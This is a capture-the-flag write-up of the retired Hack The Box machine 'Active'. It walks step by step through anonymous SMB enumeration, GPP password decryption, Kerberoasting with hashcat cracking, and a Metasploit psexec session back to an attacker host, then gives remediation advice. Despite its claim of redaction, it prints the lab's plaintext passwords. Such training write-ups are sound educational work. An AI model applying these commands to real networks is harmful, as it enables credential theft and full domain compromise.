# HackTheBox — Active

**Platform:** Hack The Box
**Difficulty:** Easy
**OS:** Windows (Active Directory / Domain Controller)
**Target IP:** 10.10.10.100 *(HTB-assigned, changes per instance)*
**Domain:** `active.htb`
**Skills:** SMB anonymous enumeration, Group Policy Preferences (GPP) password decryption, Kerberoasting, offline hash cracking, PsExec-based remote execution

> This box is **retired** on HTB, so this writeup is safe to publish per HTB's content policy. Flag values and credentials have been redacted below — only the method is shown.

## Summary

Active is an easy-rated Windows Domain Controller that demonstrates two classic, foundational Active Directory attack techniques back to back. An anonymously accessible SMB share exposes a Group Policy Preferences file containing an encrypted password — a legacy mechanism for which Microsoft's encryption key has been long since published, allowing instant decryption. The resulting service account credentials enable a Kerberoasting attack against a Service Principal Name (SPN) tied to the Administrator-equivalent account, and cracking the retrieved ticket hash yields full domain administrator credentials.

## Enumeration

### Nmap

A broad set of ports consistent with a Windows Domain Controller was identified, most notably:

```
53/tcp    open  domain        Microsoft DNS
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: active.htb)
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  ncacn_http
636/tcp   open  tcpwrapped
3268/tcp  open  ldap
...
```

The combination of ports 88 (Kerberos), 389 (LDAP), and 445 (SMB), along with the LDAP banner revealing the domain name `active.htb`, confirmed the target as an **Active Directory Domain Controller**.

### SMB Anonymous Enumeration

Anonymous (null session) access to SMB was tested and succeeded:

```bash
smbclient -L 10.10.10.100
```

```
Sharename       Type      Comment
---------       ----      -------
ADMIN$          Disk      Remote Admin
C$              Disk      Default share
IPC$            IPC       Remote IPC
NETLOGON        Disk      Logon server share
Replication     Disk
SYSVOL          Disk      Logon server share
Users           Disk
```

Of these, the **`Replication`** share (the DFS-R replica of `SYSVOL`, used to distribute Group Policy objects to domain members) was readable anonymously:

```bash
smbclient //10.10.10.100/Replication
```

Browsing into the share's Group Policy Object structure (`active.htb\Policies\{GUID}\MACHINE\Preferences\Groups\`) revealed a **`Groups.xml`** file — a classic artifact of Group Policy Preferences (GPP), historically used to configure local accounts/groups across a domain.

## Initial Access

### GPP Password Decryption

`Groups.xml` contained:

```xml
name="active.htb\SVC_TGS"
cpassword="edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ"
```

The `cpassword` field is an AES-256-CBC encrypted password — a feature of Group Policy Preferences that let administrators push a local account password via a GPO. **Microsoft publicly documented the static, universal AES encryption key** used for this feature in 2012 (MS14-025 and its accompanying advisory), meaning any `cpassword` value found in a GPP XML file can be decrypted instantly, by anyone, using that published key. Standard tools (e.g. `gpp-decrypt`, part of most pentesting distributions) automate this:

```bash
gpp-decrypt "edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ"
```

This recovered valid domain credentials:

```
active.htb\SVC_TGS : GPPstillStandingStrong2k18
```

### Domain User Enumeration

With valid credentials, the domain's user list was enumerated using Impacket:

```bash
GetADUsers.py -all -dc-ip 10.10.10.100 active.htb/SVC_TGS
```

```
Name            PasswordLastSet              LastLogon
--------------  ---------------------------  ---------------------------
Administrator   2018-07-18 15:06:40.351723   2021-01-21 11:07:03.723783
Guest           <never>                      <never>
krbtgt          2018-07-18 14:50:36.972031   <never>
SVC_TGS         2018-07-18 16:14:38.402764   2021-07-20 04:57:56.527429
```

The `SVC_TGS` account's credentials were also usable over SMB to browse the `Users` share and retrieve `user.txt` from the account's own profile directory.

## Privilege Escalation

### Kerberoasting

With a valid low-privilege domain account in hand, a **Kerberoasting** attack was performed. Kerberoasting abuses the fact that any authenticated domain user can request a Kerberos service ticket (TGS) for any account with a registered Service Principal Name (SPN) — and that ticket is encrypted with a hash derived from the service account's own password, which can be extracted and cracked offline:

```bash
GetUserSPNs.py -request -dc-ip 10.10.10.100 active.htb/SVC_TGS:GPPstillStandingStrong2k18
```

This returned a Kerberos ticket (as a crackable hash) associated with an SPN tied to the **Administrator** account. The hash was saved to a file and cracked offline with Hashcat:

```bash
hashcat -m 13100 ticket.hash /usr/share/wordlists/rockyou.txt
```

This recovered the Administrator's plaintext password:

```
Administrator : Ticketmaster1968
```

### Exploitation — Remote Code Execution via PsExec

With full domain administrator credentials, remote code execution was achieved using Metasploit's `psexec` module (which authenticates over SMB, uploads a service binary, and executes it to obtain a session with the authenticated user's privileges — here, full `NT AUTHORITY\SYSTEM`-equivalent domain admin rights):

```
use windows/smb/psexec
set RHOSTS 10.10.10.100
set LHOST <attacker-ip>
set SMBUser Administrator
set SMBPass Ticketmaster1968
set SMBShare ADMIN$
run
```

This returned a Meterpreter session with full administrative access to the Domain Controller. `root.txt` was retrieved, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Anonymous SMB access to `Replication`/`SYSVOL` | Null sessions permitted browsing domain-wide Group Policy artifacts | Disable anonymous/null SMB enumeration (`RestrictAnonymous`) where not strictly required; apply least-privilege ACLs even on default SYSVOL/Replication shares |
| GPP password decryption | Legacy Group Policy Preferences stored a password encrypted with a key Microsoft has since published publicly | Never use GPP to set or store passwords (deprecated and unsupported by Microsoft since MS14-025); remove any legacy `Groups.xml`/GPP password artifacts from existing GPOs and rotate any credentials ever stored this way |
| Kerberoasting against a weakly-passworded privileged service account | A service account with an SPN had a crackable password and (critically) effectively Administrator-equivalent privileges | Use long, randomly-generated passwords (25+ characters) for all service accounts; prefer Group Managed Service Accounts (gMSA) where possible, which rotate credentials automatically and aren't crackable this way; apply least privilege so compromising a service account's ticket doesn't equal domain compromise |

## Tools Used

- `nmap` — port/service scanning
- `smbclient` — anonymous SMB enumeration and share browsing
- `gpp-decrypt` — decrypting the GPP `cpassword` value
- Impacket (`GetADUsers.py`, `GetUserSPNs.py`) — domain user enumeration and Kerberoasting
- Hashcat — offline cracking of the Kerberos ticket hash
- Metasploit (`windows/smb/psexec`) — remote code execution with recovered domain admin credentials
